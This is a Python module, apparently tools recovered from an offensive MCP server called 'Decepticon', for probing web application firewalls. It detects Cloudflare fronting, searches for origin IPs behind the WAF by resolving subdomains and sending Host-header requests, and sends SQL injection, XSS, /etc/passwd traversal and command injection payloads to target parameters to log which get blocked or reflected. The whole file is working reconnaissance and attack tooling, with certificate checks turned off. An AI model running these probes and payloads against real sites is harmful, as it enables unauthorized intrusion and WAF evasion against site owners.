"""waf_* tools, recovered from the lost Decepticon MCP.

Names and workflow come from DECEPTICON-LIVE.md:
  waf_classify(url) -> cf-edge | origin | originless
  waf_origin(domain) -> candidate origin IPs behind the WAF
  waf_learn(url, param, cls) -> record how the WAF reacts to one payload class
  waf_assess(url, params) -> learn all, write WAF-<host>.json
"""
from __future__ import annotations

import json
import socket
import ssl
import time
import urllib.parse
import urllib.request

UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36"
PAYLOADS = {
    "sqli": ["'", "\"", "' OR 1=1-- -", "1 AND SLEEP(3)"],
    "xss": ["<script>alert(1)</script>", "\"><img src=x onerror=alert(1)>"],
    "lfi": ["../../../../etc/passwd", "....//....//etc/passwd"],
    "cmdi": [";sleep 3", "|sleep 3", "$(sleep 3)"],
    "traversal": ["..%2f..%2fetc%2fpasswd"],
}


def _fetch(url: str, headers: dict | None = None, timeout: int = 15) -> dict:
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    req = urllib.request.Request(url, headers={"User-Agent": UA, **(headers or {})})
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as resp:
            body = resp.read(300000)
            return {
                "url": resp.geturl(),
                "status": resp.status,
                "headers": {k: v for k, v in resp.headers.items()},
                "body": body[:4000].decode("utf-8", "replace"),
                "ms": int((time.time() - t0) * 1000),
            }
    except urllib.error.HTTPError as exc:
        body = exc.read(300000)
        return {
            "url": url,
            "status": exc.code,
            "headers": {k: v for k, v in (exc.headers or {}).items()},
            "body": body[:4000].decode("utf-8", "replace"),
            "ms": int((time.time() - t0) * 1000),
        }


def _host(url: str) -> str:
    return urllib.parse.urlparse(url).hostname or ""


def _ip(host: str) -> str:
    try:
        return socket.gethostbyname(host)
    except OSError:
        return ""


def classify(url: str) -> dict:
    r = _fetch(url)
    h = {k.lower(): v for k, v in r["headers"].items()}
    cf = "cf-ray" in h or "cloudflare" in h.get("server", "").lower()
    return {
        "url": r["url"], "ip": _ip(_host(r["url"])), "status": r["status"],
        "server": h.get("server", ""), "class": "cf-edge" if cf else "origin",
        "via": h.get("via", ""),
    }


def origin(domain: str) -> dict:
    apex = _ip(domain)
    names = {domain, f"direct.{domain}", f"origin.{domain}", f"server.{domain}",
             f"mail.{domain}", f"smtp.{domain}", f"cpanel.{domain}", f"webmail.{domain}",
             f"whm.{domain}", f"ftp.{domain}", f"api.{domain}"}
    try:
        names.add(socket.gethostbyaddr(apex)[0])
    except OSError:
        pass
    by_ip: dict[str, list[str]] = {}
    for name in sorted(names):
        ip = _ip(name)
        if ip:
            by_ip.setdefault(ip, []).append(name)
    verified = []
    for ip, aliases in by_ip.items():
        if ip == apex:
            continue
        for scheme in ("https", "http"):
            try:
                r = _fetch(f"{scheme}://{ip}/", headers={"Host": domain}, timeout=10)
                verified.append({"ip": ip, "names": aliases, "scheme": scheme,
                                 "status": r["status"], "server": r["headers"].get("Server", ""),
                                 "ms": r["ms"]})
                break
            except Exception as exc:  # noqa: BLE001
                last = type(exc).__name__
        else:
            verified.append({"ip": ip, "names": aliases, "error": last})
    return {"domain": domain, "apex": apex, "candidates": by_ip, "verified": verified}


def learn(url: str, param: str, cls: str = "sqli") -> dict:
    base = _fetch(url)
    out = {"url": url, "param": param, "class": cls, "baseline": {"status": base["status"], "ms": base["ms"]},
           "payloads": []}
    for payload in PAYLOADS.get(cls, PAYLOADS["sqli"]):
        sep = "&" if "?" in url else "?"
        test = f"{url}{sep}{param}={urllib.parse.quote(payload)}"
        try:
            r = _fetch(test, timeout=25)
            blocked = r["status"] in (403, 406, 429, 503)
            reflected = payload in r["body"]
            out["payloads"].append({"payload": payload, "status": r["status"], "ms": r["ms"],
                                    "blocked": blocked, "reflected": reflected,
                                    "len": len(r["body"])})
        except Exception as exc:  # noqa: BLE001
            out["payloads"].append({"payload": payload, "error": type(exc).__name__})
    return out


def assess(url: str, params: list[str], cls: str = "sqli", out_dir: str = ".") -> dict:
    host = _host(url)
    report = {"host": host, "generated": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
              "results": [learn(url, p, cls) for p in params]}
    report["blocked"] = [r["param"] for r in report["results"]
                         if any(p.get("blocked") for p in r["payloads"])]
    report["reflected"] = [r["param"] for r in report["results"]
                           if any(p.get("reflected") for p in r["payloads"])]
    path = f"{out_dir}/WAF-{host}.json"
    with open(path, "w") as fh:
        json.dump(report, fh, indent=1)
    report["written"] = path
    return report
